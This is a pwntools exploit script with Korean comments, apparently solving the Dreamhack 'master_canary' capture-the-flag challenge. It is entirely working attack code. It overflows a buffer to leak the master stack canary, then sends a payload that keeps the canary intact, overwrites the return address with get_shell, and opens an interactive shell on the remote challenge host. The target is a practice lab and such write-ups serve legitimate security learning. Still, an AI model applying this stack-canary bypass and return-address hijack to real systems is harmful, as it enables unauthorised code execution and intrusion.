from pwn import *

context.arch = "amd64"

p = remote('host3.dreamhack.games', 15220)
elf = ELF('./master_canary', checksec=False)

get_shell = elf.symbols['get_shell']
log.info(f"Target (get_shell) Address: {hex(get_shell)}")

# Canary 유출을 위한 패딩
leak_padding = b"A" * 0x8e9

p.sendlineafter(b"> ", b"1")
p.sendlineafter(b"> ", b"2")
p.sendlineafter(b"Size: ", str(len(leak_padding)).encode())
p.sendafter(b"Data: ", leak_padding)

p.recvuntil(leak_padding)
leaked_bytes = p.recvn(7)

real_canary = leaked_bytes.rjust(8, b"\x00")
log.success(f"Master Canary: {hex(u64(real_canary))}")

# Canary 우회 및 리턴 주소 변조
p.sendlineafter(b"> ", b"3")

payload = b"B" * 40
payload += real_canary
payload += b"B" * 8
payload += p64(get_shell)

p.sendlineafter(b"Leave comment: ", payload)

p.interactive()